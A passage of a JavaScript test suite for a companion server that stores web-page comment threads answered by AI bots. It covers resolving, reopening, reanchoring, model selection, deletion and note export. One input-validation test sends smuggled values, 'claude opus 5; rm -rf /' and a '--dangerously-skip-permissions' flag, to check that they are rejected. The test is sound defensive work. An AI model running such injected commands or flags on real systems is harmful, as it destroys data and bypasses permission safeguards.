    await waitFor(() => stream.events.slice(before).some(e => e.kind === 'turn-end'), 'turn-end');
  });

  // --- edit / delete / orphan -------------------------------------------
  await test('POST /orphan flags an anchor as lost', async () => {
    const r = await POST(base, '/orphan', { url: PAGE1, thread_id: t1.id, orphaned: true });
    assert.equal(r.json.thread.orphaned, true);
    const page = (await GET(base, `/page?url=${encodeURIComponent(PAGE1)}`)).json;
    assert.equal(page.threads[0].orphaned, true);
    await POST(base, '/orphan', { url: PAGE1, thread_id: t1.id, orphaned: false });
  });

  // TWO TABS THAT DISAGREE about whether a passage can be found (one still
  // loading, one with the section folded) used to flip the flag for ever: each
  // save told every tab to refetch, each refetch brought the other tab's
  // verdict, and each tab "corrected" it. Two fake tabs, doing exactly what
  // content.js does: on a `page` event, refetch, and post their own verdict
  // when the record disagrees.
  await test('two tabs that disagree about a lost passage do not flip it back and forth', async () => {
    const from = stream.events.length;
    let posts = 0;
    const tab = verdict => ({
      verdict, seen: from,
      async step() {
        const evs = stream.events.slice(this.seen);
        this.seen = stream.events.length;
        if (!evs.some(e => e.type === 'page' && e.url === PAGE1)) return;
        const page = (await GET(base, `/page?url=${encodeURIComponent(PAGE1)}`)).json;
        const t = page.threads.find(x => x.id === t1.id);
        if (!!t.orphaned !== this.verdict) { posts++; await POST(base, '/orphan', { url: PAGE1, thread_id: t1.id, orphaned: this.verdict }); }
      },
    });
    const a = tab(true), b = tab(false);
    posts++;
    await POST(base, '/orphan', { url: PAGE1, thread_id: t1.id, orphaned: true });
    const end = Date.now() + 800;
    while (Date.now() < end) { await a.step(); await b.step(); await new Promise(r => setTimeout(r, 20)); }
    assert.ok(posts <= 2, `the flag kept flipping: ${posts} saves in 0.8s`);
    const page = (await GET(base, `/page?url=${encodeURIComponent(PAGE1)}`)).json;
    assert.equal(page.threads.find(x => x.id === t1.id).orphaned, true, 'the verdict that was posted is stored');
    await POST(base, '/orphan', { url: PAGE1, thread_id: t1.id, orphaned: false });
  });

  // --- resolving a thread ------------------------------------------------
  // The reader's page has more comments on it than they can hold in their
  // head, so a thread can be marked handled: it leaves the drawer's main list
  // for a collapsed archive and its highlight turns green. Everything about it
  // has to be SERVER state — the whole point is that the green is still there
  // on the next machine, months later.
  await test('POST /resolve files a thread, and the state is in the record', async () => {
    const before = (await GET(base, `/page?url=${encodeURIComponent(PAGE1)}`)).json;
    assert.notEqual(before.threads[0].status, 'resolved', 'nothing is resolved until somebody says so');

    const r = await POST(base, '/resolve', { url: PAGE1, thread_id: t1.id, resolved: true });
    assert.equal(r.status, 200);
    assert.equal(r.json.thread.status, 'resolved');
    assert.ok(r.json.thread.resolved_at, 'stamped');
    assert.ok(r.json.thread.resolved_by, 'and attributed — a reopen cannot recover who filed it');

    const page = (await GET(base, `/page?url=${encodeURIComponent(PAGE1)}`)).json;
    assert.equal(page.threads[0].status, 'resolved', 'it survives the round trip, which is the whole feature');
    assert.ok(page.threads[0].summary, 'and it is filed with a summary, written in the same request');
  });

  await test('resolving writes an instant digest — triage never waits on an agent', async () => {
    const page = (await GET(base, `/page?url=${encodeURIComponent(PAGE1)}`)).json;
    const t = page.threads[0];
    assert.ok(t.summary.length > 3, `a placeholder is there immediately: ${JSON.stringify(t.summary)}`);
    assert.equal(t.summary_by, undefined,
      'and it is nobody\'s: summary_by is what marks the agents\' own paragraph');
  });

  await test('the agents\' paragraph replaces the placeholder, and is NOT a message', async () => {
    const page = await waitFor(async () => {
      const p = (await GET(base, `/page?url=${encodeURIComponent(PAGE1)}`)).json;
      return p.threads[0].summary_by ? p : null;
    }, 'the summary job to drain');
    const t = page.threads[0];
    assert.match(t.summary, /MOCK (claude|codex) reply\./, 'the agent wrote it');
    assert.ok(['claude', 'codex'].includes(t.summary_by), 'attributed to the agent');
    // The one thing that must never happen: a summary landing as a reply would
    // append a message, and appending a message REOPENS the thread — so the
    // feature would silently undo itself on every use.
    assert.equal(t.status, 'resolved', 'summarizing a filed thread does not reopen it');
    assert.ok(!(t.msgs || []).some(m => /file a resolved comment thread/i.test(m.text || '')),
      'and nothing about the summary turn is in the thread');
  });

  await test('a summary turn asks for the 3-to-5-sentence shape, and says it is not a reply', async () => {
    const turn = inputs(logFile).filter(t => /file a resolved comment thread/.test(t)).pop();
    assert.ok(turn, 'a summary turn went out');
    assert.ok(/^@(claude|codex) /.test(turn), 'routed like any other turn');
    assert.ok(/3 to 5 sentences/.test(turn), 'the length the reader asked for');
    assert.ok(/what the question or the comment was/.test(turn) && /what the outcome was/.test(turn),
      'and the shape: what was asked, then what came of it');
    assert.ok(/nothing you write here is posted into the/.test(turn),
      'the agent is told this is filing, not answering');
    assert.ok(!/Your reply text is posted directly into the comment thread/.test(turn),
      'and is NOT told the opposite by the ordinary comment envelope');
  });

  await test('POST /resolve reopens, and a reopened thread keeps no resolved fields', async () => {
    const r = await POST(base, '/resolve', { url: PAGE1, thread_id: t1.id, resolved: false });
    assert.equal(r.status, 200);
    assert.notEqual(r.json.thread.status, 'resolved');
    assert.equal(r.json.thread.resolved_at, undefined);
    assert.equal(r.json.thread.resolved_by, undefined);
    const page = (await GET(base, `/page?url=${encodeURIComponent(PAGE1)}`)).json;
    assert.notEqual(page.threads[0].status, 'resolved', 'open again, and indistinguishable from never-resolved');
    assert.ok(page.threads[0].summary, 'the summary survives — it is still true, and a re-resolve reuses it');
  });

  // On their own page, because these tests put messages into a thread and
  // PAGE1's message counts are asserted on further down.
  const REOPEN_URL = 'https://ledger.test/2026/reopening';
  await test('a reply REOPENS a resolved thread — new activity is the end of resolved', async () => {
    await POST(base, '/page', { url: REOPEN_URL, title: 'Reopening', site: 'ledger.test' });
    const t = (await POST(base, '/thread', {
      url: REOPEN_URL, quote: 'the sleeper is the point', prefix: '', suffix: '',
      msg: { text: 'is this still true?' },
    })).json.thread;
    await POST(base, '/resolve', { url: REOPEN_URL, thread_id: t.id, resolved: true });
    assert.equal((await GET(base, `/page?url=${encodeURIComponent(REOPEN_URL)}`)).json.threads[0].status, 'resolved');
    await POST(base, '/reply', { url: REOPEN_URL, thread_id: t.id, text: 'actually, one more thing.' });
    const page = (await GET(base, `/page?url=${encodeURIComponent(REOPEN_URL)}`)).json;
    assert.notEqual(page.threads[0].status, 'resolved', 'writing into it makes it live again');
    assert.ok(page.threads[0].summary, '…and the paragraph it was filed with is still there, unused');
  });

  await test('…and so does a BOT reply landing in one', async () => {
    const page0 = (await GET(base, `/page?url=${encodeURIComponent(REOPEN_URL)}`)).json;
    const id = page0.threads[0].id;
    const before = stream.events.length;
    await POST(base, '/reply', { url: REOPEN_URL, thread_id: id, text: '@claude one last look?' });
    // the reader's own message already reopened it; resolve again UNDER the
    // running turn, so it is the bot's answer that has to do the reopening
    await POST(base, '/resolve', { url: REOPEN_URL, thread_id: id, resolved: true });
    await waitFor(() => stream.events.slice(before).some(e => e.kind === 'turn-end'), 'the turn');
    const page = await waitFor(async () => {
      const p = (await GET(base, `/page?url=${encodeURIComponent(REOPEN_URL)}`)).json;
      return p.threads[0].status !== 'resolved' ? p : null;
    }, 'the bot reply to reopen it');
    assert.ok(page.threads[0].msgs.some(m => /MOCK claude reply/.test(m.text)), 'the answer is in the thread');
  });

  // --- ready for review --------------------------------------------------
  // The middle state, and the reason it needs no new bot-side API: a bot's
  // reply landing in a thread is what marks it, and every write goes through
  // store.appendMsg, which the bridge's `reply` event already uses. Resolving
  // is untouched — a bot can say "I did this"; it can never close the reader's
  // question.
  const READY_URL = 'https://ledger.test/2026/ready';
  await test('a bot replying into a thread marks it READY FOR REVIEW, never resolved', async () => {
    await POST(base, '/page', { url: READY_URL, title: 'Ready', site: 'ledger.test' });
    const t = (await POST(base, '/thread', {
      url: READY_URL, quote: 'the sleeper is the point', prefix: '', suffix: '',
      msg: { text: '@claude can you fix the units here?' },
    })).json.thread;
    const page = await waitFor(async () => {
      const p = (await GET(base, `/page?url=${encodeURIComponent(READY_URL)}`)).json;
      return p.threads[0].status === 'ready' ? p : null;
    }, 'the bot answer to mark it');
    assert.equal(page.threads[0].id, t.id);
    assert.ok(page.threads[0].addressed_at, 'stamped');
    assert.match(String(page.threads[0].addressed_by), /^claude/, 'and the bot is named as the claimant');
    assert.notEqual(page.threads[0].status, 'resolved', 'the reader files it, and nothing else does');
  });

  await test('the READER writing there makes it their open question again', async () => {
    const id = (await GET(base, `/page?url=${encodeURIComponent(READY_URL)}`)).json.threads[0].id;
    await POST(base, '/reply', { url: READY_URL, thread_id: id, text: 'not quite — the second half.' });
    const p = (await GET(base, `/page?url=${encodeURIComponent(READY_URL)}`)).json;
    assert.notEqual(p.threads[0].status, 'ready');
    assert.equal(p.threads[0].addressed_at, undefined);
    assert.equal(p.threads[0].addressed_by, undefined, 'no addressed fields left behind: state, not history');
  });

  await test('POST /addressed is the reader\'s "not done", and only clears', async () => {
    const id = (await GET(base, `/page?url=${encodeURIComponent(READY_URL)}`)).json.threads[0].id;
    // put it back into the state by hand — the symmetric direction exists so a
    // second reader can hand a thread over without replying into it
    const on = await POST(base, '/addressed', { url: READY_URL, thread_id: id, addressed: true });
    assert.equal(on.status, 200);
    assert.equal(on.json.thread.status, 'ready');

    const off = await POST(base, '/addressed', { url: READY_URL, thread_id: id, addressed: false });
    assert.equal(off.status, 200);
    assert.notEqual(off.json.thread.status, 'ready');
    const p = (await GET(base, `/page?url=${encodeURIComponent(READY_URL)}`)).json;
    assert.notEqual(p.threads[0].status, 'ready', 'it survives the round trip');
    assert.notEqual(p.threads[0].status, 'resolved', '…and nothing was filed on the reader\'s behalf');

    // a form has no booleans, and the reading room's button posts one
    const bare = await POST(base, '/addressed', { url: READY_URL, thread_id: id });
    assert.equal(bare.status, 200);
    assert.notEqual(bare.json.thread.status, 'ready', 'an absent flag means "not done"');
    assert.equal((await POST(base, '/addressed', { url: READY_URL, thread_id: 'no-such' })).status, 404);
  });

  await test('filing a ready thread spends the claim, and reopening does not restore it', async () => {
    const id = (await GET(base, `/page?url=${encodeURIComponent(READY_URL)}`)).json.threads[0].id;
    await POST(base, '/addressed', { url: READY_URL, thread_id: id, addressed: true });
    const filed = await POST(base, '/resolve', { url: READY_URL, thread_id: id, resolved: true });
    assert.equal(filed.json.thread.status, 'resolved');
    assert.notEqual(filed.json.thread.status, 'ready', 'the reader looked; the claim has done its job');
    assert.equal(filed.json.thread.status, 'resolved', 'the one stored status says the same');
    // a filed thread cannot be handed back as "ready" without reopening it
    // first — that jump is what used to store both flags at once
    const jump = await POST(base, '/addressed', { url: READY_URL, thread_id: id, addressed: true });
    assert.equal(jump.status, 409);
    assert.match(jump.json.error, /reopen it first/);
    // …and "not done" on a filed thread is no move at all: it stays filed
    const notDone = await POST(base, '/addressed', { url: READY_URL, thread_id: id, addressed: false });
    assert.equal(notDone.json.thread.status, 'resolved');
    const back = await POST(base, '/resolve', { url: READY_URL, thread_id: id, resolved: false });
    assert.notEqual(back.json.thread.status, 'resolved');
    assert.notEqual(back.json.thread.status, 'ready',
      '"not done" is what a reopen means — it must not land back in Ready for review');
    // …and let the filing turn that /resolve queued drain before anything else
    // snapshots the bridge's inputs: a straggler would land in someone's slice
    await waitFor(() => inputs(logFile).some(t => /file a resolved comment thread/.test(t)
      && /2026\/ready/.test(t)), 'the filing turn to drain');
  });

  // --- the passage moved, and the page found it again ---------------------
  // A bot's change rewrites the quoted passage: the highlight orphans and the
  // reader loses all bearing on where the change landed. The bot has said what
  // it now reads; the EXTENSION locates that on the live page (this companion
  // has no DOM and must never rewrite an anchor on a claim alone) and posts
  // the proven anchor here, where it is made durable for the next visit, the
  // phone, and every other tab.
  const MOVED_URL = 'https://ledger.test/2026/moved';
  await test('POST /reanchor moves a ready thread onto the wording a bot quoted back', async () => {
    await POST(base, '/page', { url: MOVED_URL, title: 'Moved', site: 'ledger.test' });
    const WAS = 'the walk back to the tram stop was quieter than it has been in years';
    const NOW = 'the walk back to the tram stop was quiet, and unhurried';
    const t = (await POST(base, '/thread', {
      url: MOVED_URL, quote: WAS, prefix: 'the season with a draw.', suffix: '— not angry',
      msg: { text: 'tighten this?' },
    })).json.thread;

    // not yet: nobody has answered here, and nobody has claimed a new wording
    assert.equal((await POST(base, '/reanchor',
      { url: MOVED_URL, thread_id: t.id, quote: NOW })).status, 409);

    // the bot's answer, exactly as one arrives — the reply path that already
    // marks the thread addressed is the same one that carries the claim
    await POST(base, '/reply', {
      url: MOVED_URL, thread_id: t.id,
      text: '@claude tighten this. [mock:reads:' + NOW + ']',
    });
    const ready = await waitFor(async () => {
      const p = (await GET(base, `/page?url=${encodeURIComponent(MOVED_URL)}`)).json;
      return p.threads[0].status === 'ready' ? p : null;
    }, 'the thread to go ready');
    assert.equal(ready.threads[0].quote, WAS, 'the anchor is still the old wording until a page proves otherwise');

    const r = await POST(base, '/reanchor', {
      url: MOVED_URL, thread_id: t.id, quote: NOW,
      prefix: 'the season with a draw.', suffix: '. Nobody sang',
    });
    assert.equal(r.status, 200);
    assert.equal(r.json.changed, true);
    const p = (await GET(base, `/page?url=${encodeURIComponent(MOVED_URL)}`)).json;
    assert.equal(p.threads[0].quote, NOW, 'the anchor is the new wording, durably');
    assert.equal(p.threads[0].prior_quote, WAS, 'and the original is kept — it is the "was" half of the diff');
    assert.equal(p.threads[0].orphaned, false, 'the anchor was just found, so the record stops saying it is lost');
    assert.ok(p.threads[0].reanchored_at, 'stamped');

    const again = await POST(base, '/reanchor', { url: MOVED_URL, thread_id: t.id, quote: NOW });
    assert.equal(again.json.changed, false, 'a second tab locating the same passage is not a second rewrite');

    // the one thing the companion IS the authority on: which wording may be
    // written. A client cannot use this door to set a quote to anything it likes.
    const forged = await POST(base, '/reanchor',
      { url: MOVED_URL, thread_id: t.id, quote: 'whatever the client felt like' });
    assert.equal(forged.status, 409);
    assert.equal((await GET(base, `/page?url=${encodeURIComponent(MOVED_URL)}`)).json.threads[0].quote, NOW);
    assert.equal((await POST(base, '/reanchor', { url: MOVED_URL, thread_id: 'no-such', quote: NOW })).status, 404);
  });

  await test('/resolve refuses a thread that is not there, and /summarize queues on demand', async () => {
    const gone = await POST(base, '/resolve', { url: REOPEN_URL, thread_id: 'no-such-thread', resolved: true });
    assert.equal(gone.status, 404);
    const id = (await GET(base, `/page?url=${encodeURIComponent(REOPEN_URL)}`)).json.threads[0].id;
    const sentBefore = inputs(logFile).filter(t => /file a resolved comment thread/.test(t)).length;
    const again = await POST(base, '/summarize', { url: REOPEN_URL, thread_id: id });
    assert.equal(again.status, 200);
    await waitFor(() => inputs(logFile).filter(t => /file a resolved comment thread/.test(t)).length > sentBefore,
      'a second summary turn');
  });

  await test('POST /edit rewrites your own message and refuses the bots\'', async () => {
    const page = (await GET(base, `/page?url=${encodeURIComponent(PAGE1)}`)).json;
    const mine = page.threads[0].msgs[1];
    const bot = page.threads[0].msgs[3];
    const okEdit = await POST(base, '/edit', { url: PAGE1, thread_id: t1.id, ts: mine.ts, text: 'Second thought, revised.', resend: false });
    assert.equal(okEdit.json.msg.text, 'Second thought, revised.');
    const denied = await POST(base, '/edit', { url: PAGE1, thread_id: t1.id, ts: bot.ts, text: 'nope' });
    assert.equal(denied.status, 403);
  });

  // --- model selection --------------------------------------------------
  await test('GET /models reports what the running bridge announced', async () => {
    const r = await GET(base, '/models');
    assert.equal(r.json.bridge, 'running');
    assert.deepEqual(r.json.current, { claude: 'claude-fable-5', codex: 'gpt-5.6-sol' });
    assert.ok(r.json.options.claude.includes('claude-opus-5'));
    assert.ok(r.json.options.codex.includes('gpt-5.5'));
    assert.deepEqual(r.json.status.claude, {
      pct: 4, tokens: r.json.status.claude.tokens, window: 1000000,
      model: 'claude-fable-5', last_relay_at: null, last_relay_tier: null,
    });
    assert.ok(r.json.status.claude.tokens >= 42000, 'occupancy passes through');
    assert.equal(r.json.status.codex.window, 1050000);
    assert.equal(r.json.status.auto_relay, true);
    // effort options come from the same completion_context the models do
    assert.deepEqual(r.json.effort.current, { claude: 'medium', codex: 'medium' });
    assert.deepEqual(r.json.effort.options.claude, ['low', 'medium', 'high', 'xhigh', 'max']);
    assert.ok(r.json.effort.options.codex.includes('ultra'));
    assert.equal(r.json.verbosity, 'short');
    // …and so does the command table the drawer's /help popup and slash menu
    // read: passed through as the bridge sent it, hints and scopes intact
    const lasso = (r.json.commands || []).find(c => c.cmd === '/lasso');
    assert.ok(lasso && lasso.hint && lasso.scope.includes('plugin'), 'the command table passes through');
  });

  await test('the models broadcast carries the command table too', () => {
    const ev = stream.events.filter(e => e.type === 'models' && e.commands).pop();
    assert.ok(ev, 'a models event with commands was broadcast');
    assert.ok(ev.commands.some(c => c.cmd === '/help'));
  });

  await test('the bridge status event broadcast a models event', () => {
    const ev = stream.events.filter(e => e.type === 'models').pop();
    assert.ok(ev, 'a models event');
    assert.equal(ev.current.claude, 'claude-fable-5');
    assert.equal(ev.status.claude.pct, 4);
    assert.equal(ev.status.auto_relay, true);
  });

  await test('a model chosen while the bridge is live is relayed at once — and still stored', async () => {
    const before = stream.events.length;
    const sentBefore = inputs(logFile).length;
    const r = await POST(base, '/model', { agent: 'claude', model: 'claude-opus-5' });
    // `applies:'now'` is the whole difference from the sleeping case below
    assert.deepEqual(r.json, { ok: true, queued: true, applies: 'now' });
    await waitFor(() => inputs(logFile).length > sentBefore, 'control turn at the bridge');
    assert.deepEqual(inputs(logFile).slice(sentBefore), ['/model @claude claude-opus-5']);
    const ev = await waitFor(() => stream.events.slice(before).find(e => e.type === 'models'), 'models event');
    assert.deepEqual(ev.current, { claude: 'claude-opus-5', codex: 'gpt-5.6-sol' });
    // a control turn is not a page turn: no thread ever hears about it
    assert.equal(stream.events.slice(before).filter(e => e.type === 'chat').length, 0);
    const models = (await GET(base, '/models')).json;
    assert.equal(models.current.claude, 'claude-opus-5');
    // relaying it is not instead of remembering it: the next bridge gets it too
    const cfg = JSON.parse(fs.readFileSync(
      path.join(root, '.botference', 'plugin', 'config.json'), 'utf8'));
    assert.equal(cfg.agents.model.claude, 'claude-opus-5', 'the preference is on disk');
    assert.deepEqual(cfg.agents.model_options.claude,
      ['claude-fable-5', 'claude-opus-5', 'claude-haiku-4-5'],
      'and so are the lists the bridge advertised, for the pickers to use while it sleeps');
  });

  await test('token creep is not broadcast; a pct change is', async () => {
    const quiet = stream.events.length;
    await POST(base, '/reply', { url: PAGE1, thread_id: '__page__', text: '@claude quick one' });
    await waitFor(() => stream.events.slice(quiet).some(e => e.kind === 'turn-end'), 'turn-end');
    assert.equal(stream.events.slice(quiet).filter(e => e.type === 'models').length, 0,
      'a heartbeat status that only moved tokens is not news');
    const before = stream.events.length;
    await POST(base, '/reply', { url: PAGE1, thread_id: '__page__', text: '@claude another [mock:pct]' });
    await waitFor(() => stream.events.slice(before).some(e => e.kind === 'turn-end'), 'turn-end');
    const ev = stream.events.slice(before).find(e => e.type === 'models');
    assert.ok(ev, 'an occupancy change reaches every tab');
    assert.equal(ev.status.claude.pct, 9);
    assert.equal(ev.status.codex.pct, 7);
    assert.ok(ev.status.claude.tokens > 42000, 'the payload still carries live tokens');
  });

  await test('POST /relay hands the control turn to the bridge verbatim', async () => {
    const before = stream.events.length;
    const sentBefore = inputs(logFile).length;
    const r = await POST(base, '/relay', { agent: 'both' });
    assert.deepEqual(r.json, { ok: true, queued: true });
    await waitFor(() => inputs(logFile).length > sentBefore, 'relay at the bridge');
    assert.deepEqual(inputs(logFile).slice(sentBefore), ['/relay @both']);
    assert.equal(stream.events.slice(before).filter(e => e.type === 'chat').length, 0,
      'a control turn is not a page turn');
    for (const agent of ['claude', 'codex']) {
      const n = inputs(logFile).length;
      assert.equal((await POST(base, '/relay', { agent })).json.ok, true);
      await waitFor(() => inputs(logFile).length > n, `relay @${agent}`);
      assert.deepEqual(inputs(logFile).slice(n), [`/relay @${agent}`]);
    }
    const bad = await POST(base, '/relay', { agent: 'everyone' });
    assert.equal(bad.status, 400);
    assert.equal(bad.json.ok, false);
  });

  await test('POST /model refuses a bad agent, a bad id, and an unlisted model', async () => {
    const bad = [
      { agent: 'gemini', model: 'claude-opus-5' },
      { agent: 'claude', model: 'claude opus 5; rm -rf /' },
      { agent: 'claude', model: 'gpt-5.5' },
      { agent: 'claude', model: '--dangerously-skip-permissions' },
    ];
    for (const body of bad) {
      const r = await POST(base, '/model', body);
      assert.equal(r.status, 400, JSON.stringify(body));
      assert.equal(r.json.ok, false);
    }
  });

  await test('POST /delete removes a message, then the thread', async () => {
    const page = (await GET(base, `/page?url=${encodeURIComponent(PAGE1)}`)).json;
    const ts = page.threads[0].msgs[1].ts;
    await POST(base, '/delete', { url: PAGE1, thread_id: t1.id, ts });
    let after = (await GET(base, `/page?url=${encodeURIComponent(PAGE1)}`)).json;
    assert.equal(after.threads[0].msgs.length, 3);
    await POST(base, '/delete', { url: PAGE1, thread_id: t1.id });
    after = (await GET(base, `/page?url=${encodeURIComponent(PAGE1)}`)).json;
    assert.equal(after.threads.length, 0);
    const idx = (await GET(base, '/index')).json;
    assert.equal(idx[crypto.createHash('sha1').update(PAGE1).digest('hex')].threads, 0);
  });

  await test('a Gemini video watch is relayed to the page it belongs to', async () => {
    const url = 'https://ledger.test/2026/the-clip';
    await POST(base, '/page', { url, title: 'The Clip', site: 'ledger.test' });
    const before = stream.events.length;
    const r = await POST(base, '/thread', {
      url, quote: 'the clip', prefix: '', suffix: '',
      msg: { text: '@claude what does this clip say? [mock:video]' },
    });
    assert.equal(r.json.queued, true);
    await waitFor(() => stream.events.slice(before).some(e => e.kind === 'turn-end'), 'turn-end');
    const watches = stream.events.slice(before).filter(e => e.kind === 'video-watch');
    assert.deepEqual(watches.map(e => e.state), ['start', 'done'],
      'both edges of the watch reach the drawer');
    assert.match(watches[0].url, /youtube\.com\/watch\?v=/);
    assert.equal(watches[0].url, watches[1].url);
    // …and the report reaches the thread as a message from the watcher itself
    const replies = stream.events.slice(before).filter(e => e.kind === 'reply');
    const g = replies.find(e => e.msg && e.msg.author === 'gemini');
    assert.ok(g, 'the gemini report is a message in the thread');
    assert.match(g.msg.text, /Gemini · watched/);
    const page = (await GET(base, `/page?url=${encodeURIComponent(url)}`)).json;
    assert.ok(page.threads[0].msgs.some(m => m.author === 'gemini'),
      'and it is stored with the thread, not dropped');
  });

  await test('deleting a thread\'s last message deletes the thread', async () => {
    const url = 'https://ledger.test/2026/solo-comment';
    await POST(base, '/page', { url, title: 'Solo Comment', site: 'ledger.test' });
    const t = (await POST(base, '/thread', {
      url, quote: 'one quote', prefix: '', suffix: '', msg: { text: 'only comment' },
    })).json.thread;
    const r = await POST(base, '/delete', { url, thread_id: t.id, ts: t.msgs[0].ts });
    assert.equal(r.json.ok, true);
    assert.equal(r.json.thread_deleted, true, 'the caller learns the highlight is gone');
    const page = (await GET(base, `/page?url=${encodeURIComponent(url)}`)).json;
    assert.deepEqual(page.threads, [], 'no empty thread left behind');
    const key = crypto.createHash('sha1').update(url).digest('hex');
    const idx = (await GET(base, '/index')).json;
    assert.equal(idx[key].threads, 0, 'index count follows');
    const onDisk = JSON.parse(fs.readFileSync(path.join(root, '.botference', 'plugin', 'pages', `${key}.json`), 'utf8'));
    assert.deepEqual(onDisk.threads, []);
  });

  await test('reading a page prunes empty threads left by older builds', async () => {
    process.env.BOTFERENCE_PROJECT_ROOT = root;
    const store = await import('../store.mjs');
    const url = 'https://ledger.test/2026/legacy-damage';
    const page = store.blankPage({ url, title: 'Legacy Damage', site: 'ledger.test' });
    page.threads = [
      { id: 't-1-aaaa', quote: 'gone', prefix: '', suffix: '', orphaned: false, msgs: [] },
      { id: 't-2-bbbb', quote: 'kept', prefix: '', suffix: '', orphaned: false,
        msgs: [{ author: 'angadh', ts: new Date().toISOString(), text: 'still here' }] },
    ];
    store.savePage(page);
    const key = crypto.createHash('sha1').update(url).digest('hex');
    assert.equal((await GET(base, '/index')).json[key].threads, 2, 'damaged record starts with two');
    const served = (await GET(base, `/page?url=${encodeURIComponent(url)}`)).json;
    assert.deepEqual(served.threads.map(t => t.id), ['t-2-bbbb'], 'served record is healed');
    const onDisk = JSON.parse(fs.readFileSync(path.join(root, '.botference', 'plugin', 'pages', `${key}.json`), 'utf8'));
    assert.deepEqual(onDisk.threads.map(t => t.id), ['t-2-bbbb'], 'and so is the file');
    assert.equal((await GET(base, '/index')).json[key].threads, 1, 'and the index');
  });

  await test('tool-activity room entries are kept but flagged kind:"tools"', async () => {
    const url = 'https://ledger.test/2026/tool-activity';
    const vaultFile = path.join(vault, 'Web Clippings', 'Tool Activity.md');
    await POST(base, '/page', { url, title: 'Tool Activity', site: 'ledger.test' });
    const before = stream.events.length;
    const t = (await POST(base, '/thread', {
      url, quote: 'a claim worth checking', prefix: '', suffix: '',
      msg: { text: '@claude verify this [mock:tools]' },
    })).json.thread;
    await waitFor(() => stream.events.slice(before).some(e => e.kind === 'turn-end'), 'turn-end');
    const replies = stream.events.slice(before).filter(e => e.kind === 'reply');
    assert.equal(replies.length, 3, 'two tool summaries and the answer');
    assert.equal(replies[0].msg.kind, 'tools', 'flagged by the :tools stream id');
    assert.equal(replies[1].msg.kind, 'tools', 'flagged by shape when unstreamed');
    assert.equal(replies[2].msg.kind, undefined, 'the answer stays unmarked');
    const page = (await GET(base, `/page?url=${encodeURIComponent(url)}`)).json;
    const msgs = page.threads[0].msgs;
    assert.deepEqual(msgs.map(m => m.kind), [undefined, 'tools', 'tools', undefined]);
    assert.ok(msgs[1].text.startsWith('Explored'), 'the tool text is kept, not dropped');
    assert.equal(msgs[3].text, 'MOCK claude reply.');

    const r = await POST(base, '/export', { url });
    assert.equal(r.json.path, vaultFile);
    const note = fs.readFileSync(vaultFile, 'utf8');
    assert.ok(!note.includes('Explored'), 'the note omits tool activity');
    assert.ok(note.includes('> [!note] Claude\n> MOCK claude reply.'), 'but keeps the answer, in a callout');
    // the comment made with the highlight is written above its quote (comment-first)
    assert.ok(/@claude verify this \[mock:tools\]\n\n> /.test(note), note);
    assert.equal(t.msgs.length, 1);
  });

  await test('a summoned build agent\'s cards nest under the reply that summoned them', async () => {
    const url = 'https://ledger.test/2026/summoned-agent';
    await POST(base, '/page', { url, title: 'Summoned', site: 'ledger.test' });
    const before = stream.events.length;
    await POST(base, '/thread', {
      url, quote: 'a plan worth building', prefix: '', suffix: '',
      msg: { text: '@claude make it [mock:summon]' },
    });
    await waitFor(() => stream.events.slice(before).some(e => e.kind === 'turn-end'), 'turn-end');
    const replies = stream.events.slice(before).filter(e => e.kind === 'reply').map(e => e.msg);
    const summoner = replies.find(m => m.author === 'claude');
    assert.ok(summoner.stream_id, 'the bot\'s reply keeps the bridge\'s stream id');
    const cards = replies.filter(m => m.author === 'agent');
    assert.equal(cards.length, 3, 'working card, tools card, report');
    assert.deepEqual(cards.map(c => c.agent.status), ['working', 'done', 'done']);
    assert.deepEqual(cards.map(c => c.kind), [undefined, 'tools', undefined]);
    for (const c of cards) {
      assert.equal(c.parent_ts, summoner.ts, 'every card hangs under the summoner\'s message');
      assert.equal(c.agent.summoned_by, 'claude');
      assert.equal(c.agent.parent_stream_id, summoner.stream_id);
    }
    // the agent's live text rode the wire with its meta, so the drawer can
    // type it inside the card rather than as a speaker of its own
    const live = stream.events.slice(before).filter(e => e.kind === 'stream' && e.model === 'agent');
    assert.ok(live.length && live[0].agent && live[0].agent.id === cards[0].agent.id);
    // what was STORED: the report replaced the working card in place
    const page = (await GET(base, `/page?url=${encodeURIComponent(url)}`)).json;
    const msgs = page.threads[0].msgs;
    assert.deepEqual(msgs.map(m => m.author), ['angadh', 'claude', 'agent', 'agent', 'claude'].map((a, i) => i === 0 ? msgs[0].author : a));
    const stored = msgs.filter(m => m.author === 'agent');
    assert.equal(stored.length, 2, 'one report card and one tools card — the working card is gone');
    const report = stored.find(m => m.kind !== 'tools');
    assert.equal(report.text, 'MOCK agent report.');
    assert.equal(report.agent.status, 'done');
    assert.equal(report.agent.elapsed_s, 7);
    assert.equal(report.ts, cards[0].ts, 'and it kept the working card\'s ts and place');
    assert.equal(report.parent_ts, msgs[1].ts);
    assert.equal(msgs[1].stream_id, summoner.stream_id, 'the parent is findable by its stream id');
    assert.equal(msgs[4].text, 'MOCK claude after the build.', 'and the summoner was woken');
    assert.equal(page.threads[0].status, 'ready', 'the wake-up reply marks the thread, not the card');
  });

  // --- export -----------------------------------------------------------
  // the "everything" note, kept so the comments-only test can prove that
  // asking for everything again puts back exactly what was there before
  let expectedAll = '';
  await test('POST /export writes the Obsidian note byte-for-byte', async () => {
    const url = 'https://example.test/export-fixture';
    await POST(base, '/page', { url, title: 'Export Fixture', site: 'example.test' });
    await POST(base, '/thread', {
      url, quote: 'Quote one goes here.', prefix: 'a ', suffix: ' b',
      msg: { text: 'A neat point.' },
    });
    const second = await POST(base, '/thread', {
      url, quote: 'Quote two — with an em dash.', prefix: 'c ', suffix: ' d',
      msg: { text: '@claude is this right?' },
    });
    await waitFor(() => fs.existsSync(path.join(root, '.botference', 'plugin', 'pages',
      `${crypto.createHash('sha1').update(url).digest('hex')}.json`)), 'page file');
    const seen = () => (JSON.parse(fs.readFileSync(path.join(root, '.botference', 'plugin', 'pages',
      `${crypto.createHash('sha1').update(url).digest('hex')}.json`), 'utf8')));
    await waitFor(() => seen().threads[1].msgs.length === 2, 'bot reply on thread two');
    await POST(base, '/reply', { url, thread_id: '__page__', text: '@claude what is this about?' });
    await waitFor(() => seen().page_chat.length === 2, 'bot reply in the page chat');
    assert.equal(second.json.thread.msgs[0].text, '@claude is this right?');

    const r = await POST(base, '/export', { url });
    assert.equal(r.json.ok, true);
    const expected = [
      '---',
      `url: ${url}`,
      'site: example.test',
      `saved: ${new Date().toISOString().slice(0, 10)}`,
      'tags: [botference-discuss]',
      '---',
      '',
      '# Export Fixture',
      '',
      // the defaults: comment_order 'comment-first' puts the comment made
